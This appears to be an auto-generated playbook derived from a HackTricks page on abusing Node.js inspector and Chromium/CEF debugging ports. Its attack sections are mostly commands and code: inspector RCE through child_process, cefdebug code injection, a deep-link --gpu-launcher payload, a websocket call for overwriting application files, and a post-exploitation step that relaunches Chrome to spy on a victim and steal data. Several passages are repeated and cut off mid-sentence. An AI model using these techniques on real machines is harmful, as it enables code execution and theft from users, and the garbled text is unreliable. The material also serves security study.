# Node inspector/CEF debug abuse

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0BD78E5A0F1F0340`
> Repository: shishirsub10/hacktricks
> Original path: linux-hardening/privilege-escalation/electron-cef-chromium-debugger-abuse.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/electron-cef-chromium-debugger-abuse.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

From the docs: When started with the --inspect switch, a Node.js process listens for a debugging client. By default, it will listen at host and port 127.0.0.1:9229. Each process is also assigned a unique UUID. Inspector clients must know and specify host address, port, and UUID to connect. A full URL will look something like ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e. {% hint style="warning" %} Since the debugger has full access to the Node.js execution environment, a malicious actor able to connect to this port may be able to execute arbitrary code on behalf of the Node.js process (potential privilege escalation). {% endhint %} There are several ways to start an inspector: Whe

## Concept

From the docs: When started with the --inspect switch, a Node.js process listens for a debugging client. By default, it will listen at host and port 127.0.0.1:9229. Each process is also assigned a unique UUID. Inspector clients must know and specify host address, port, and UUID to connect. A full URL will look something like ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e. {% hint style="warning" %} Since the debugger has full access to the Node.js execution environment, a malicious actor able to connect to this port may be able to execute arbitrary code on behalf of the Node.js process (potential privilege escalation). {% endhint %} There are several ways to start an inspector: Whe

## Objective

Reproduce the documented solution for Node inspector/CEF debug abuse and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Information
- Starting inspector in running processes
- Connect to inspector/debugger
- Connect to inspector/debugger (command 2)

## Tools

file

## Phases

### analysis: Basic Information

From the docs: When started with the --inspect switch, a Node.js process listens for a debugging client. By default, it will listen at host and port 127.0.0.1:9229. Each process is also assigned a unique UUID. Inspector clients must know and specify host address, port, and UUID to connect. A full URL will look something like ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e. {% hint style="warning" %} Since the debugger has full access to the Node.js execution environment, a malicious act

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk is equivalent to --inspect

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

**Expected:** Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
...
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369

### analysis: Starting inspector in running processes

You can send the signal SIGUSR1 to a running nodejs process to make it start the inspector in the default port. However, note that you need to have enough privileges, so this might grant you privileged access to information inside the process but no a direct privilege escalation. {% hint style="info" %} This is useful in containers because shutting down the process and starting a new one with --inspect is not an option because the container will be killed with the process. {% endhint %}

```bash
kill -s SIGUSR1 
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

### analysis: Connect to inspector/debugger

To connect to a Chromium-based browser, the chrome://inspect or edge://inspect URLs can be accessed for Chrome or Edge, respectively. By clicking the Configure button, it should be ensured that the target host and port are correctly listed. The image shows a Remote Code Execution (RCE) example: Using the command line you can connect to a debugger/inspector with: The tool https://github.com/taviso/cefdebug, allows to find inspectors running locally and inject code into them. {% hint style="info"

```bash
node inspect :
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

**Expected:** shows a Remote Code Execution (RCE) example: Using the command line you can connect to a debugger/inspector with: The tool https://github.

### analysis: Connect to inspector/debugger (command 2)

To connect to a Chromium-based browser, the chrome://inspect or edge://inspect URLs can be accessed for Chrome or Edge, respectively. By clicking the Configure button, it should be ensured that the target host and port are correctly listed. The image shows a Remote Code Execution (RCE) example: Using the command line you can connect to a debugger/inspector with: The tool https://github.com/taviso/cefdebug, allows to find inspectors running locally and inject code into them. {% hint style="info"

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

**Expected:** shows a Remote Code Execution (RCE) example: Using the command line you can connect to a debugger/inspector with: The tool https://github.

### exploitation: RCE in NodeJS Debugger/Inspector

{% hint style="info" %} If you came here looking how to get RCE from a XSS in Electron please check this page. {% endhint %} Some common ways to obtain RCE when you can connect to a Node inspector is using something like (looks that this won't work in a connection to Chrome DevTools protocol):

```javascript
process.mainModule.require('child_process').exec('calc')
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require('child_process').spawnSync('calc.exe')
Browser.open(JSON.stringify({url: "c:\\windows\\system32\\calc.exe"}))
```

### exploitation: Parameter Injection via Deep Links

In the CVE-2021-38112 Rhino security discovered that an application based on CEF registered a custom URI in the system (workspaces://) that received the full URI and then launched the CEF based application with a configuration that was partially constructing from that URI. It was discovered that the URI parameters where URL decoded and used to launch the CEF basic application, allowing a user to inject the flag --gpu-launcher in the command line and execute arbitrary things. So, a payload like:

Documented artifact:
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE

### analysis: Overwrite Files

Change the folder where downloaded files are going to be saved and download a file to overwrite frequently used source code of the application with your malicious code.

```javascript
ws = new WebSocket(url); //URL of the chrome devtools service
ws.send(JSON.stringify({
    id: 42069,
    method: 'Browser.setDownloadBehavior',
    params: {
        behavior: 'allow',
        downloadPath: '/code/'
    }
}));
```

### exploitation: Post-Exploitation

In a real environment and after compromising a user PC that uses Chrome/Chromium based browser you could launch a Chrome process with the debugging activated and port-forward the debugging port so you can access it. This way you will be able to inspect everything the victim does with Chrome and steal sensitive information. The stealth way is to terminate every Chrome process and then call something like

```bash
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `linux-hardening/privilege-escalation/electron-cef-chromium-debugger-abuse.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/electron-cef-chromium-debugger-abuse.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
